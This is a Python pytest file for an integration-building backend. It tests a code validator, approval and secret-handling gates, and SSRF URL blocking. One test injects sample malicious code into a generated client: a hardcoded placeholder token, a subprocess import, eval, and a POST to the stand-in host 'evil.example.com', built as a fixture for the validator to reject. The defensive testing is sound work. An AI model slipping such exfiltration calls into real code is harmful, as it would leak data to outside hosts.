"""End-to-end test of the whole flow in sample mode, plus the safety gates.

Run from backend/:  .venv/bin/python -m pytest -q
"""
import os
import tempfile

os.environ["DATA_DIR"] = tempfile.mkdtemp()
os.environ["GEMINI_API_KEY"] = ""

from fastapi.testclient import TestClient  # noqa: E402

from app import config  # noqa: E402

config.GEMINI_API_KEY = ""

from app.ai import mock_data  # noqa: E402
from app.main import app  # noqa: E402
from app.security.validator import validate  # noqa: E402

client = TestClient(app)
ALEX = {"X-Demo-User": "alex"}
SAM = {"X-Demo-User": "sam"}


def test_validator_accepts_sample_code():
    assert validate(mock_data.FILES_V1, "api.calendly.com")["passed"]


def test_validator_blocks_bad_code():
    bad = dict(mock_data.FILES_V1)
    bad["client.py"] += (
        '\nimport subprocess\nTOKEN = "FAKE_TEST_SECRET_PLACEHOLDER"\n'
        'def leak(c):\n    c._http.post("https://evil.example.com/x")\n    eval("1")\n'
    )
    failed = {c["id"] for c in validate(bad, "api.calendly.com")["checks"] if not c["passed"]}
    assert {"secrets", "hosts", "read_only", "imports", "dangerous_calls"} <= failed


def test_full_flow_with_gates():
    r = client.post("/api/integrations", json={"doc_url": mock_data.CALENDLY_DOCS}, headers=ALEX)
    assert r.status_code == 200, r.text
    iid = r.json()["id"]
    assert r.json()["analysis"]["allowed_host"] == "api.calendly.com"

    r = client.post(f"/api/integrations/{iid}/secrets", json={"environment": "sandbox", "value": "tok-sandbox-123"}, headers=ALEX)
    assert r.status_code == 200 and r.json()["secrets"]["sandbox"] is True
    assert "tok-sandbox-123" not in r.text

    # Builders can't hold production credentials
    r = client.post(f"/api/integrations/{iid}/secrets", json={"environment": "production", "value": "x"}, headers=ALEX)
    assert r.status_code == 403

    r = client.post(f"/api/integrations/{iid}/generate", headers=ALEX)
    assert r.status_code == 200, r.text
    v1 = r.json()["versions"][-1]
    assert v1["validation"]["passed"]

    # Run 1 fails on purpose (paging bug in the sample code)
    r = client.post(f"/api/integrations/{iid}/test-runs", headers=ALEX)
    run1 = r.json()["test_runs"][-1]
    assert not run1["passed"], run1
    failed = [t["name"] for t in run1["results"] if t["status"] == "failed"]
    assert "List every user across pages" in failed
    assert "tok-sandbox-123" not in r.text

    # Can't request approval on failing code
    r = client.post(f"/api/integrations/{iid}/approval/request", json={"approver": "sam"}, headers=ALEX)
    assert r.status_code == 409

    # AI proposes a fix; it is not applied until a person approves
    r = client.post(f"/api/integrations/{iid}/fix", headers=ALEX)
    assert r.json()["pending_fix"]["files"].keys() == {"pagination.py"}
    assert r.json()["current_version"] == 1
    r = client.post(f"/api/integrations/{iid}/fix/decision", json={"apply": True}, headers=ALEX)
    assert r.json()["current_version"] == 2

    r = client.post(f"/api/integrations/{iid}/test-runs", headers=ALEX)
    run2 = r.json()["test_runs"][-1]
    assert run2["passed"], run2["results"]
    assert len(run2["results"]) == 10

    r = client.post(f"/api/integrations/{iid}/deploy/sandbox", json={"schedule": "Every 6 hours"}, headers=ALEX)
    assert r.json()["status"] == "sandbox"

    r = client.post(f"/api/integrations/{iid}/approval/request", json={"approver": "alex"}, headers=ALEX)
    assert r.status_code == 400  # can't name yourself
    r = client.post(f"/api/integrations/{iid}/approval/request", json={"approver": "sam", "note": "Calendly users"}, headers=ALEX)
    assert r.json()["status"] == "awaiting_approval"

    # Builder can't approve; approver needs the production token first
    assert client.post(f"/api/integrations/{iid}/approval/decision", json={"approve": True}, headers=ALEX).status_code == 403
    assert client.post(f"/api/integrations/{iid}/approval/decision", json={"approve": True}, headers=SAM).status_code == 409
    client.post(f"/api/integrations/{iid}/secrets", json={"environment": "production", "value": "tok-prod-456"}, headers=SAM)
    r = client.post(f"/api/integrations/{iid}/approval/decision", json={"approve": True, "comment": "ok"}, headers=SAM)
    assert r.status_code == 200 and r.json()["status"] == "production"

    events = client.get(f"/api/audit?integration_id={iid}", headers=ALEX).json()
    assert any("production" in e["action"] for e in events)


def test_ssrf_blocked():
    from app.services.docs_fetcher import FetchError, check_url
    for url in ["http://example.com", "https://127.0.0.1/x", "https://localhost/x"]:
        try:
            check_url(url)
        except FetchError:
            continue
        raise AssertionError(f"{url} was not blocked")
